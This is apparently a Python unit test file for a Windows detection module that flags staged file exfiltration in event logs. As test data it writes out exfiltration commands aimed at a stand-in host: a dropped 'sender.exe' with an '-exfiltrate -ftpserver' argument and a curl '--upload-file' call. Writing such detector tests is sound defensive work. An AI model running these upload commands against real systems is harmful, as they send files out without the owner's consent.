import unittest

from oxmole.detection import collect
from oxmole.windows_staged_transfer import _requested
from test_windows_sigma import record


SOURCE = r"c:\work\briefing.pdf.exe"
CLIENT = r"c:\work\sender.exe"
ORIGIN = "{3646d382-8dff-4be1-9a9a-7bbb5b156a92}"
CHILD = "{9a629cc5-1c92-4092-9cdf-64fc9b00c09c}"
REQUEST = CLIENT + r" -exfiltrate -ftpserver archive.example.test -file c:\work\sample.txt"


def event(code, sec, **fields):
    entry = record(code, fields)
    entry["raw_text"] = entry["raw_text"].replace("09:32:01", f"09:32:{sec:02}")
    return entry


def data():
    return {"origin": event(1, 2, Image=SOURCE, ProcessGuid=ORIGIN, ProcessId="1204", CommandLine=SOURCE),
            "write": event(11, 3, Image=SOURCE, ProcessGuid=ORIGIN, ProcessId="1204", TargetFilename=CLIENT),
            "transfer": event(1, 9, Image=CLIENT, ProcessGuid=CHILD, ProcessId="1402", CommandLine=REQUEST)}


def signals(rows, model=False):
    observations = collect(rows.items(), model)
    return {r.ident: t for r in observations for t, _, why in r.corroborated_signals if "document-named-program" in why}


class StagedTransfer(unittest.TestCase):
    def test_role_specific_citations_and_order_independent_join(self):
        expected = {"origin": "TA0002", "write": "", "transfer": "TA0010"}
        for model in (False, True):
            self.assertEqual(signals(dict(reversed(list(data().items()))), model), expected)

    def test_command_line_semantics_and_dos_operand(self):
        self.assertTrue(_requested(CLIENT, REQUEST.replace(r"c:\work\sample", r"c:\\work\\sample")))
        for old, new in ((" -file ", " -memo "), ("archive.example.test", "127.0.0.1"),
                         (r"c:\work\sample", r"c:\work\..\sample"), (" -file ", " -file -file ")):
            self.assertFalse(_requested(CLIENT, REQUEST.replace(old, new)))
        curl = r"c:\tools\curl.exe"
        self.assertTrue(_requested(curl, curl + r" --upload-file c:\work\sample.txt https://archive.example.test/"))

    def test_conflicting_sources_and_intervening_mutations(self):
        for case in ("origin", "write", "transfer", "host", "time", "ordinary", "pid", "delete", "two-writers"):
            with self.subTest(case=case):
                rows = data()
                if case in rows:
                    del rows[case]
                elif case in {"delete", "two-writers"}:
                    rows["change"] = event(23 if case == "delete" else 11, 4 if case == "delete" else 3,
                                           Image=r"c:\work\updater.exe", ProcessId="1234", ProcessGuid=CHILD,
                                           TargetFilename=CLIENT)
                else:
                    key, old, new = {"host": ("write", "station.branch.local", "station.other.local"),
                        "time": ("transfer", "09:32:09", "09:32:01"), "pid": ("write", "1204", "1206"),
                        "ordinary": ("origin", "briefing.pdf.exe", "archive-tool.exe")}[case]
                    rows[key]["raw_text"] = rows[key]["raw_text"].replace(old,new)
                self.assertFalse(signals(rows))
